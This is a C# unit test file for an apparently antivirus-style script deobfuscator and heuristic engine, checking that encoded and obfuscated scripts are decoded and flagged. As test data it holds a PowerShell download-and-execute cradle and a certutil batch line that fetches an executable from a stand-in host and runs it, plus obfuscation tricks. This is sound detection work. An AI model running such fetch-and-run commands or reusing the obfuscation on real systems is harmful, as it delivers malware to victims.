using System.Text;
using Santalla.Engine.Heuristics;

namespace Santalla.Tests;

/// <summary>Fase B2: desofuscación estática de scripts (los textos de prueba nunca se ejecutan).</summary>
public class DeobfuscationTests : IDisposable
{
    private readonly TestEnv _env = new();
    private const string Cradle = "IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/a')";

    private static bool AnyLayerContains(string text, string needle) =>
        ScriptDeobfuscator.Layers(text).Any(l => l.Text.Contains(needle, StringComparison.OrdinalIgnoreCase));

    [Fact]
    public void Encoded_command_and_base64_literals_are_decoded()
    {
        var enc = Convert.ToBase64String(Encoding.Unicode.GetBytes(Cradle));
        Assert.True(AnyLayerContains($"powershell -nop -w hidden -enc {enc}", "DownloadString"));
        var b64 = Convert.ToBase64String(Encoding.UTF8.GetBytes(Cradle));
        Assert.True(AnyLayerContains($"$x = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('{b64}'))", "DownloadString"));
        Assert.True(AnyLayerContains($"import base64\nexec(base64.b64decode('{b64}'))", "DownloadString"));
    }

    [Fact]
    public void Character_codes_format_operator_and_concatenation_are_resolved()
    {
        var codes = string.Join("+", "Invoke-Expression".Select(c => $"[char]{(int)c}"));
        Assert.True(AnyLayerContains(codes, "Invoke-Expression"));
        Assert.True(AnyLayerContains("String.fromCharCode(" + string.Join(",", "WScript.Shell".Select(c => (int)c)) + ")", "WScript.Shell"));
        Assert.True(AnyLayerContains("Execute(" + string.Join(" & ", "CreateObject".Select(c => $"Chr({(int)c})")) + ")", "CreateObject"));
        Assert.True(AnyLayerContains("& (\"{2}{0}{1}\" -f 'ke-Expr','ession','Invo') $c", "Invoke-Expression"));
        Assert.True(AnyLayerContains("$a = 'Down'+'loadStr'+'ing'", "DownloadString"));
        Assert.True(AnyLayerContains("p`ow`er`shell", "powershell"));
    }

    [Fact]
    public void Batch_variables_and_reversed_strings_are_resolved()
    {
        Assert.True(AnyLayerContains("@echo off\nset a=power\nset b=shell\n%a%%b% -nop -c dir", "powershell -nop"));
        Assert.True(AnyLayerContains("x = StrReverse(\"llehS.tpircSW\")", "WScript.Shell"));
    }

    [Fact]
    public void Limits_hold_for_pathological_input()
    {
        // Base64 que decodifica a sí mismo en cadena: la profundidad y el número de capas están acotados.
        var s = "x";
        for (var i = 0; i < 10; i++) s = $"FromBase64String('{Convert.ToBase64String(Encoding.UTF8.GetBytes(s + new string('y', 20)))}')";
        var layers = ScriptDeobfuscator.Layers(s);
        Assert.True(layers.Count <= ScriptDeobfuscator.MaxLayers);
        Assert.All(layers, l => Assert.InRange(l.Depth, 1, ScriptDeobfuscator.MaxDepth));
        Assert.DoesNotContain(ScriptDeobfuscator.Layers(new string('A', 200_000)), l => l.Depth > 1);
    }

    [Fact]
    public async Task Engine_flags_techniques_hidden_behind_encoding()
    {
        using var rt = _env.Runtime();
        var enc = Convert.ToBase64String(Encoding.Unicode.GetBytes(Cradle));
        var t = TestEnv.Target(_env.File("update.ps1", $"Start-Process powershell -ArgumentList '-enc {enc}'"));
        var f = (await new ScriptHeuristicEngine(rt.Db.Behavior).AnalyzeAsync([t], CancellationToken.None))[t];
        Assert.Contains(f, x => x.RuleId == "ps.download_exec" && x.Evidence!.Contains("-EncodedCommand"));
        Assert.Contains(f, x => x.RuleId == "obf.hidden_payload");
        // Un script administrativo corriente no produce hallazgos de ocultación.
        var admin = TestEnv.Target(_env.File("backup.ps1", "Get-ChildItem C:\\Datos -Recurse | Copy-Item -Destination D:\\Copia -Force"));
        var fa = (await new ScriptHeuristicEngine(rt.Db.Behavior).AnalyzeAsync([admin], CancellationToken.None)).GetValueOrDefault(admin) ?? [];
        Assert.False(fa.Any(x => x.RuleId.StartsWith("obf.")), string.Join(" | ", fa.Select(x => x.RuleId + ":" + x.Evidence)));
    }

    [Fact]
    public void Character_code_arrays_converted_in_a_loop_are_decoded_only_when_printable()
    {
        // Patrón visto en el laboratorio (1607): códigos en un array y String.fromCharCode(c[i]) dentro de un bucle.
        var js = $"var c=[{string.Join(",", Cradle.Select(ch => (int)ch))}];var s='';for(var i=0;i<c.length;i++){{s+=String.fromCharCode(c[i]);}}";
        Assert.True(AnyLayerContains(js, "DownloadString"));
        // Una tabla numérica sin conversión a caracteres, o con valores no imprimibles, no se interpreta como texto.
        Assert.Empty(ScriptDeobfuscator.Layers("var t=[1,2,3,4,5,6,7,8,9,10,11,12,13,14];"));
        Assert.False(AnyLayerContains("var t=[200,201,202,203,204,205,206,207,208,209,210,211];String.fromCharCode(t[0]);", "È"));
    }

    [Fact]
    public async Task Batch_that_downloads_to_temp_and_runs_it_is_suspicious()
    {
        using var rt = _env.Runtime();
        var bat = TestEnv.Target(_env.File("get.bat", "certutil -urlcache -split -f http://example.invalid/p.exe %TEMP%\\p.exe && start %TEMP%\\p.exe"));
        var f = (await new ScriptHeuristicEngine(rt.Db.Behavior).AnalyzeAsync([bat], CancellationToken.None))[bat];
        Assert.Contains(f, x => x.RuleId == "bat.download_run");
        Assert.True(f.Sum(x => x.Weight) >= 50, string.Join(" | ", f.Select(x => $"{x.RuleId}:{x.Weight}")));
        // Descargar sin ejecutar lo descargado no activa la regla combinada.
        var only = TestEnv.Target(_env.File("cache.bat", "certutil -urlcache -split -f http://example.invalid/list.txt %TEMP%\\list.txt"));
        var fo = (await new ScriptHeuristicEngine(rt.Db.Behavior).AnalyzeAsync([only], CancellationToken.None)).GetValueOrDefault(only) ?? [];
        Assert.DoesNotContain(fo, x => x.RuleId == "bat.download_run");
    }

    public void Dispose() => _env.Dispose();
}
